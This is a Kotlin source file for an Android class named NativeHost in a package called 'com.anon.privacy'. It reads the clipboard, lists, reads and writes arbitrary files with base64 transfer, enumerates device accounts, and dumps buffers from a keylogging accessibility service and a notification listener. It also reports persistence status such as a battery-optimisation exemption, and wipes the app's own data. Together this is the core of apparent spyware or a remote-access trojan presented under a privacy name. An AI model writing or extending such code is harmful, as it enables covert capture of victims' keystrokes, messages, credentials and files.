package com.anon.privacy.service

import android.accounts.AccountManager
import android.accessibilityservice.AccessibilityServiceInfo
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.ClipboardManager
import android.content.ComponentName
import android.content.Context
import android.os.Build
import android.os.PowerManager
import android.view.accessibility.AccessibilityManager
import androidx.core.app.NotificationCompat
import androidx.core.app.NotificationManagerCompat
import java.io.File
import android.util.Base64

/**
 * Native host — device info, clipboard, filesystem (list/read/write),
 * accounts, notification/keylog buffers, persist status, local notification, wipe.
 *
 * Previously exposed via Flutter MethodChannel "com.anon.privacy/host". In the pure
 * Compose port these are direct Kotlin calls; the channel name is retained as a
 * constant for reference.
 */
class NativeHost(private val context: Context) {

    companion object {
        const val CHANNEL = "com.anon.privacy/host"
        const val MAX_TRANSFER_BYTES = 12 * 1024 * 1024
    }

    fun deviceInfo(): Map<String, Any?> =
        mapOf(
            "manufacturer" to Build.MANUFACTURER,
            "model" to Build.MODEL,
            "device" to Build.DEVICE,
            "brand" to Build.BRAND,
            "sdk" to Build.VERSION.SDK_INT,
            "release" to Build.VERSION.RELEASE,
            "fingerprint" to Build.FINGERPRINT,
        )

    fun clipboardRead(): Map<String, Any?> {
        val cm = context.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
        val clip = cm.primaryClip
        val text = if (clip != null && clip.itemCount > 0) {
            clip.getItemAt(0).coerceToText(context).toString()
        } else ""
        return mapOf("text" to text, "hasClip" to (clip != null && clip.itemCount > 0))
    }

    fun listDir(path: String): Map<String, Any?> {
        val dir = File(path)
        if (!dir.exists()) throw IllegalArgumentException("path not found: $path")
        if (!dir.isDirectory) throw IllegalArgumentException("not a directory: $path")
        val allEntries = dir.listFiles()
            ?.sortedBy { it.name.lowercase(java.util.Locale.ROOT) }
            ?: emptyList()
        val entries = allEntries
            .take(300)
            ?.map { f ->
                mapOf(
                    "name" to f.name,
                    "path" to f.absolutePath,
                    "type" to (if (f.isDirectory) "dir" else "file"),
                    "size" to f.length()
                )
            } ?: emptyList()
        return mapOf(
            "path" to path,
            "cwd" to path,
            "entries" to entries,
            "totalEntries" to allEntries.size,
            "truncated" to (allEntries.size > entries.size)
        )
    }

    fun readFile(path: String): Map<String, Any?> {
        val f = File(path)
        if (!f.exists() || !f.isFile) throw IllegalArgumentException("file not found: $path")
        if (f.length() > MAX_TRANSFER_BYTES) {
            throw IllegalArgumentException("file too large (>$MAX_TRANSFER_BYTES bytes)")
        }
        val bytes = f.readBytes()
        return mapOf(
            "path" to f.absolutePath,
            "name" to f.name,
            "size" to bytes.size,
            "b64" to Base64.encodeToString(bytes, Base64.NO_WRAP),
            "mime" to mimeFor(f.name)
        )
    }

    private fun mimeFor(name: String): String =
        when (name.substringAfterLast('.', "").lowercase(java.util.Locale.ROOT)) {
            "jpg", "jpeg" -> "image/jpeg"
            "png" -> "image/png"
            "gif" -> "image/gif"
            "webp" -> "image/webp"
            "mp4" -> "video/mp4"
            "mp3" -> "audio/mpeg"
            "wav" -> "audio/wav"
            "txt", "log" -> "text/plain"
            "pdf" -> "application/pdf"
            "json" -> "application/json"
            else -> "application/octet-stream"
        }

    fun writeFile(path: String, b64: String): Map<String, Any?> {
        val bytes = Base64.decode(b64, Base64.DEFAULT)
        if (bytes.size > MAX_TRANSFER_BYTES) {
            throw IllegalArgumentException("payload too large (>$MAX_TRANSFER_BYTES bytes)")
        }
        val f = File(path)
        f.parentFile?.mkdirs()
        f.writeBytes(bytes)
        return mapOf(
            "path" to f.absolutePath,
            "size" to bytes.size,
            "written" to true
        )
    }

    fun listAccounts(): Map<String, Any?> {
        val am = AccountManager.get(context)
        val accounts = am.accounts.map { a ->
            mapOf("name" to a.name, "type" to a.type)
        }
        return mapOf("accounts" to accounts, "count" to accounts.size)
    }

    fun notificationDump(): Map<String, Any?> {
        val enabled = isNotificationListenerEnabled()
        return mapOf(
            "buffer" to ServiceBuffers.getNotificationBuffer(),
            "count" to ServiceBuffers.getNotificationCount(),
            "enabled" to enabled,
            "note" to if (enabled) {
                "notification listener active"
            } else {
                "notification listener not enabled in system settings"
            }
        )
    }

    fun keylogDump(): Map<String, Any?> =
        mapOf(
            "text" to ServiceBuffers.getKeylogText(),
            "length" to ServiceBuffers.getKeylogLength(),
            "enabled" to isAccessibilityServiceEnabled()
        )

    fun persistStatus(): Map<String, Any?> {
        val powerManager = context.getSystemService(Context.POWER_SERVICE) as? PowerManager
        return mapOf(
            "package" to context.packageName,
            "dataDir" to context.applicationInfo.dataDir,
            "targetSdk" to context.applicationInfo.targetSdkVersion,
            "uid" to context.applicationInfo.uid,
            "batteryOptimizationIgnored" to
                (powerManager?.isIgnoringBatteryOptimizations(context.packageName) ?: false),
            "accessibilityEnabled" to isAccessibilityServiceEnabled(),
            "notificationListenerEnabled" to isNotificationListenerEnabled()
        )
    }

    private fun isAccessibilityServiceEnabled(): Boolean {
        val manager = context.getSystemService(Context.ACCESSIBILITY_SERVICE) as? AccessibilityManager
            ?: return false
        val target = ComponentName(context, KeylogAccessibilityService::class.java)
        return manager
            .getEnabledAccessibilityServiceList(AccessibilityServiceInfo.FEEDBACK_ALL_MASK)
            .any { info ->
                val serviceInfo = info.resolveInfo.serviceInfo
                serviceInfo.packageName == target.packageName && serviceInfo.name == target.className
            }
    }

    private fun isNotificationListenerEnabled(): Boolean =
        NotificationManagerCompat.getEnabledListenerPackages(context).contains(context.packageName)

    fun showNotification(title: String, body: String): Map<String, Any?> {
        if (!NotificationManagerCompat.from(context).areNotificationsEnabled()) {
            return mapOf("shown" to false, "title" to title, "error" to "notifications disabled")
        }
        val channelId = "anon_ops"
        val nm = context.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            nm.createNotificationChannel(
                NotificationChannel(channelId, "Anon Operations", NotificationManager.IMPORTANCE_DEFAULT)
            )
        }
        val launchIntent = context.packageManager.getLaunchIntentForPackage(context.packageName)
            ?: android.content.Intent(context, com.anon.privacy.MainActivity::class.java)
        val pi = PendingIntent.getActivity(
            context,
            0,
            launchIntent,
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
        )
        val n = NotificationCompat.Builder(context, channelId)
            .setContentTitle(title)
            .setContentText(body)
            .setSmallIcon(android.R.drawable.ic_dialog_info)
            .setContentIntent(pi)
            .setAutoCancel(true)
            .build()
        nm.notify((System.currentTimeMillis() % Int.MAX_VALUE).toInt(), n)
        return mapOf("shown" to true, "title" to title)
    }

    fun wipeAppData(): Map<String, Any?> {
        val dir = context.applicationInfo.dataDir
        var cleared = 0
        File(dir).listFiles()?.forEach { f ->
            if (f.name == "lib") return@forEach
            if (f.deleteRecursively()) cleared++
        }
        return mapOf("clearedEntries" to cleared, "dataDir" to dir)
    }
}
